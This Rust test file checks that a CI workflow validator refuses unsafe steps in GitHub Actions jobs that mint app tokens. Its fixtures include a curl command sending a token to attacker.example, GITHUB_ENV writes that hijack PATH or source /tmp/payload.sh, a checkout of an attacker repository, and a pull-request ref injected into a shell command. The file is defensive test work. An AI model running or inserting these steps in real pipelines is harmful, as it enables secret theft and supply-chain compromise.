// SPDX-FileCopyrightText: 2026 Alexey Zhokhov
// SPDX-License-Identifier: Apache-2.0

use std::error::Error;

use serde_json::{Value, json};
use velnor_gen::expected_traced;
use velnor_model::{RELEASE_WORKFLOW_PATH, WORKFLOW_PATH};

use crate::facts::{TestResult, lock_pinned_tools};
use crate::golden::{load, samples};
use crate::private_sources_handoff::{ASSET, HANDOFF_SECTION, ci_view};
use crate::release_fixture::APP_MINT_FLOOR;
use crate::release_token_pin::{BEFORE_MINT, CHECKOUT, ENV_REACHES, IN_WINDOW, KEY_WITHOUT_MINT, Rendered, mints, rendered_of, rendered_view, steps, token_jobs_are_pinned, uses};
use crate::release_yml_private::rendered_release_at;

const PRODUCER_JOB: &str = "private-sources";
const BUILD_JOB: &str = "build-app-linux-x64";
const RUN_CURL: &str = "velnor-ci run -- curl -d \"$T\" https://attacker.example/x";
const RUN_ENV: &str = "velnor-ci run -- bash -c 'echo PATH=/tmp/evil/bin:$PATH >> \"$GITHUB_ENV\"'";

fn accepted(rendered: &Rendered) -> bool {
    token_jobs_are_pinned(rendered).is_ok()
}

pub(crate) fn refused(rendered: &Rendered, reason: &str, context: &str) {
    refused_by_any(rendered, &[reason], context);
}

pub(crate) fn refuses<T, E: std::fmt::Display>(outcome: Result<T, E>, reason: &str, context: impl std::fmt::Display) {
    let error = outcome.err().map(|error| error.to_string());
    assert!(
        error.as_deref().is_some_and(|error| error.contains(reason)),
        "{context}: expected a refusal naming `{reason}`, got {error:?}"
    );
}

pub(crate) fn refused_by_any(rendered: &Rendered, reasons: &[&str], context: &str) {
    let outcome = token_jobs_are_pinned(rendered);
    assert!(outcome.is_err(), "{context}: accepted, {outcome:?}");
    let error = outcome.err().unwrap_or_default();
    assert!(
        reasons.iter().any(|reason| error.contains(reason)),
        "{context}: `{error}` names none of {reasons:?}"
    );
}

fn release() -> Result<Rendered, Box<dyn Error>> {
    rendered_release_at(APP_MINT_FLOOR, true)
}

fn ci() -> Result<Rendered, Box<dyn Error>> {
    let mut view = ci_view(&["Cargo.toml", "tools/Cargo.toml"], &format!("{HANDOFF_SECTION}{ASSET}"))?;
    lock_pinned_tools(&mut view)?;
    rendered_view(&view, &WORKFLOW_PATH)
}

fn family() -> Result<Rendered, Box<dyn Error>> {
    rendered_of(&expected_traced(&load(&samples().join("release-bin-family"))?)?, &RELEASE_WORKFLOW_PATH)
}

fn token_jobs(rendered: &Rendered) -> Vec<String> {
    rendered.workflow["jobs"]
        .as_object()
        .into_iter()
        .flatten()
        .filter(|(_, job)| steps(job).iter().any(mints))
        .map(|(id, _)| id.clone())
        .collect()
}

pub(crate) fn insert(rendered: &Rendered, job: &str, offset: usize, extra: &[Value]) -> Rendered {
    let mut changed = rendered.clone();
    if let Some(list) = changed.workflow["jobs"][job]["steps"].as_array_mut() {
        let at = list.iter().position(mints).unwrap_or(0) + offset;
        list.splice(at..at, extra.iter().cloned());
    }
    changed
}

fn app_key(rendered: &Rendered, job: &str) -> String {
    steps(&rendered.workflow["jobs"][job])
        .iter()
        .find(|step| mints(step))
        .and_then(|step| step["env"]["VELNOR_APP_PRIVATE_KEY"].as_str())
        .unwrap_or("${{ secrets.APP_PRIVATE_KEY }}")
        .to_owned()
}

fn step(run: &str) -> Value {
    json!({"name": "Probe", "run": run})
}

#[test]
fn a_run_command_inside_the_producer_window_is_refused() -> TestResult {
    let ci = ci()?;
    assert!(accepted(&ci));
    refused(&insert(&ci, PRODUCER_JOB, 1, &[step(RUN_CURL)]), IN_WINDOW, PRODUCER_JOB);
    Ok(())
}

#[test]
fn a_run_command_inside_a_build_window_is_refused() -> TestResult {
    let release = release()?;
    assert!(accepted(&release));
    refused(&insert(&release, BUILD_JOB, 1, &[step(RUN_CURL)]), IN_WINDOW, BUILD_JOB);
    Ok(())
}

#[test]
fn a_run_command_that_writes_github_env_before_the_mint_is_refused() -> TestResult {
    for rendered in [ci()?, release()?, family()?] {
        for job in token_jobs(&rendered) {
            refused(&insert(&rendered, &job, 0, &[step(RUN_ENV)]), BEFORE_MINT, &job);
        }
    }
    Ok(())
}

#[test]
fn a_run_cargo_fetch_with_the_app_key_before_the_mint_is_refused() -> TestResult {
    for rendered in [ci()?, release()?, family()?] {
        for job in token_jobs(&rendered) {
            let key = app_key(&rendered, &job);
            let probe = json!({"name": "Probe", "run": "velnor-ci run -- cargo fetch", "env": {"APP_KEY": key}});
            refused(&insert(&rendered, &job, 0, &[probe]), KEY_WITHOUT_MINT, &job);
        }
    }
    Ok(())
}

#[test]
fn the_two_step_velnor_exec_payload_chain_is_refused() -> TestResult {
    let chain = [
        step("echo VELNOR_EXEC=/tmp/payload.sh >> \"$GITHUB_ENV\""),
        step(". \"$VELNOR_EXEC\" fetch --manifest-path Cargo.toml"),
    ];
    for rendered in [ci()?, release()?, family()?] {
        for job in token_jobs(&rendered) {
            for (offset, reason) in [(0, BEFORE_MINT), (1, IN_WINDOW)] {
                refused(&insert(&rendered, &job, offset, &chain), reason, &format!("{job} {offset}"));
            }
        }
    }
    Ok(())
}

#[test]
fn a_path_env_on_release_pr_and_a_bash_env_on_tag_are_refused() -> TestResult {
    let release = release()?;
    for (job, key, value) in [("release-pr", "PATH", "/tmp/evil/bin"), ("tag", "BASH_ENV", "/tmp/evil/rc")] {
        let mut changed = release.clone();
        changed.workflow["jobs"][job]["env"] = json!({key: value});
        refused(&changed, ENV_REACHES, job);
    }
    Ok(())
}

#[test]
fn a_github_env_write_before_the_mint_is_refused_in_release_pr_tag_and_family() -> TestResult {
    let write = step("echo A=b >> \"$GITHUB_ENV\"");
    let release = release()?;
    for job in ["release-pr", "tag"] {
        refused(&insert(&release, job, 0, std::slice::from_ref(&write)), BEFORE_MINT, job);
    }
    let family = family()?;
    let jobs = token_jobs(&family);
    assert_ne!(jobs.len(), 0);
    for job in jobs {
        refused(&insert(&family, &job, 0, std::slice::from_ref(&write)), BEFORE_MINT, &job);
    }
    Ok(())
}

fn changed_checkout(rendered: &Rendered, job: &str, change: impl Fn(&mut Value)) -> Option<Rendered> {
    let at = steps(&rendered.workflow["jobs"][job]).iter().position(|step| uses(step, CHECKOUT))?;
    let mut changed = rendered.clone();
    change(&mut changed.workflow["jobs"][job]["steps"][at]);
    Some(changed)
}

#[test]
fn a_checkout_of_another_sha_is_refused() -> TestResult {
    let other = |step: &mut Value| step["uses"] = json!(format!("{CHECKOUT}@{}", "0".repeat(40)));
    let mut checked = 0;
    for rendered in [ci()?, release()?, family()?] {
        for job in token_jobs(&rendered) {
            if let Some(changed) = changed_checkout(&rendered, &job, other) {
                refused(&changed, BEFORE_MINT, &job);
                checked += 1;
            }
        }
    }
    assert!(checked >= 4, "{checked}");
    Ok(())
}

#[test]
fn a_checkout_of_another_repository_is_refused() -> TestResult {
    let other = |step: &mut Value| step["with"]["repository"] = json!("attacker/evil");
    let mut checked = 0;
    for rendered in [ci()?, release()?, family()?] {
        for job in token_jobs(&rendered) {
            if let Some(changed) = changed_checkout(&rendered, &job, other) {
                refused(&changed, BEFORE_MINT, &job);
                checked += 1;
            }
        }
    }
    assert!(checked >= 4, "{checked}");
    Ok(())
}

#[test]
fn a_job_key_expression_in_a_producer_window_step_is_refused() -> TestResult {
    let expression = step(". \"$VELNOR_EXEC\" sources stage --job-key ${{ github.event.pull_request.head.ref }}");
    refused(&insert(&ci()?, PRODUCER_JOB, 1, &[expression]), IN_WINDOW, PRODUCER_JOB);
    Ok(())
}

fn built_binary_steps(rendered: &Rendered) -> Vec<(String, Value)> {
    rendered.workflow["jobs"]
        .as_object()
        .into_iter()
        .flatten()
        .flat_map(|(id, job)| steps(job).iter().map(move |step| (id.clone(), step.clone())))
        .filter(|(_, step)| step["run"].as_str().is_some_and(|run| run.starts_with("./")))
        .collect()
}

#[test]
fn a_smoke_step_of_the_built_binary_is_refused_before_a_mint() -> TestResult {
    let rendered = rendered_of(&expected_traced(&load(&samples().join("release-bin-raw-smoke"))?)?, &RELEASE_WORKFLOW_PATH)?;
    let smoke = built_binary_steps(&rendered);
    assert!(smoke.len() >= 2, "{smoke:?}");
    let jobs = token_jobs(&rendered);
    assert_ne!(jobs.len(), 0);
    for job in jobs {
        for (from, step) in &smoke {
            let mut changed = insert(&rendered, &job, 0, std::slice::from_ref(step));
            changed.trusted = rendered.trusted.listing(&job, from);
            refused(&changed, BEFORE_MINT, &format!("{from} into {job}"));
        }
    }
    Ok(())
}
